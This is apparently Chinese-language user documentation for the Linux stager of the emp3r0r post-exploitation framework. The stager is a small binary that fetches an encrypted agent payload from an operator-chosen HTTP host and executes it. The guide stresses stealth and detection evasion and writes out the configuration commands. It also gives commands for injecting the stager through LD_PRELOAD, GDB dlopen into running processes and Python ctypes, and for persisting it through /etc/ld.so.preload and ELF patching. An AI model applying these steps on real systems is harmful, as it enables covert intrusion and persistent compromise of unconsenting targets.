# Linux Stager

Linux stager 是一个小型可执行文件或共享库，旨在下载并执行完整的 emp3r0r agent payload。它支持 AES 加密和压缩，以规避检测并确保安全投递。

## 特性

- **占用空间小**：下载和执行 agent 的代码极简。
- **加密**：使用 AES-128-CTR 解密 payload。
- **压缩**：支持 DEFLATE 压缩以减小 payload 大小。
- **灵活投递**：通过 HTTP 下载 payload。
- **格式**：可以构建为 ELF 可执行文件或共享对象 (`.so`)。
- **隐蔽性**：**强烈推荐**使用 `.so` 格式以实现隐蔽性。它可以加载到现有进程中或通过 `LD_PRELOAD` 执行，与独立可执行文件相比，检测难度显著增加。

## 配置

stager 通过 emp3r0r 控制台中的 `stager` 模块进行配置。

### 选项

| 选项            | 描述                                                 | 默认值  |
| :-------------- | :--------------------------------------------------- | :------ |
| `BUILD_EXE`     | 构建为可执行文件 (`yes`) 或共享对象 (`no`)。         | `no`    |
| `ARCH`          | 目标架构 (`amd64`, `386`, `arm`, `riscv64`)。        | `amd64` |
| `DOWNLOAD_HOST` | 托管 payload 的 HTTP 服务器 (例如 `192.168.1.100`)。 |         |
| `DOWNLOAD_PORT` | HTTP 服务器的端口。                                  | `8000`  |
| `DOWNLOAD_PATH` | 服务器上 payload 的路径 (例如 `/agent`)。            | `/`     |
| `DOWNLOAD_KEY`  | 用于加密 payload 的 AES 密钥。                       |         |

## 使用方法

1.  **启动监听器**：确保您有一个 HTTP 监听器正在运行，用于提供加密的 agent payload。您可以使用独立监听器工具 `emp3r0r-listener`。
2.  **配置 Stager**：
    ```bash
    use stager
    set DOWNLOAD_HOST 192.168.1.100
    set DOWNLOAD_PORT 8080
    set DOWNLOAD_KEY my_secret_key
    set BUILD_EXE no
    run
    ```
3.  **部署**：将生成 stager 二进制文件（例如 `stager.so` 或 `stager`）。将其上传到目标机器。
4.  **执行**：
    - **共享对象 (`.so`)**：
      - **LD_PRELOAD** (最简单)：注入到良性进程中。
        ```bash
        LD_PRELOAD=./stager.so ls
        ```
      - **GDB**：使用 GDB 注入到正在运行的进程中（需要 `ptrace` 权限）。
        ```bash
        gdb -n -q -batch -ex "attach <PID>" -ex "call dlopen(\"/path/to/stager.so\", 2)" -ex "detach" -ex "quit"
        ```
      - **语言运行时**：使用 Python、Perl 或 Ruby 加载库。
        ```bash
        python3 -c 'import ctypes; ctypes.CDLL("./stager.so")'
        ```
      - **持久化**：将路径添加到 `/etc/ld.so.preload`（需要 root 权限）以将其加载到每个新进程中。
      - **ELF Patching**：使用 emp3r0r 中的 `elf_patch` 模块或 `patchelf` 等工具将 stager 添加为合法二进制文件的依赖项。
    - **可执行文件**：直接运行：`./stager`

## 手动编译

您也可以从位于 `core/modules/stager/` 的源代码手动编译 stager。

```bash
cd core/modules/stager
# 如果需要，编辑 stager.c 以设置宏，或通过 make 传递
make stager_so
```
